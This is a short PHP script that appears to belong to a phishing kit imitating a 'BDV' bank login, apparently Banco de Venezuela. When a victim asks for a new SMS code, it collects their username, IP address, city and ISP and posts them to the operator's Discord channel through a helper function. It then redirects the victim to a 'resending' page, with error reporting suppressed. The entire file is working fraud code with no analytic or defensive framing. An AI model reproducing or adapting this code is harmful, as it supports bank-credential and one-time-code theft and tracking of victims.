<?php
error_reporting(0);
include('config.php');
session_start();

$nombre = isset($_SESSION['nombre']) ? $_SESSION['nombre'] : 'Desconocido';
$ip     = get_real_ip();
$loc    = get_location($ip);

enviarADiscord("🔄 BDV Login — Reenvío de Código", [
    "👤 Usuario"   => "``$nombre``",
    "📍 Ciudad"    => "``{$loc['linea']}``",
    "🌐 IP"        => "``{$loc['ip']}``",
    "📡 Proveedor" => "``{$loc['isp']}``",
    "📢 Estado"    => "Solicitó nuevo código SMS",
]);

header('Location: reenviando.html');
exit();
?>
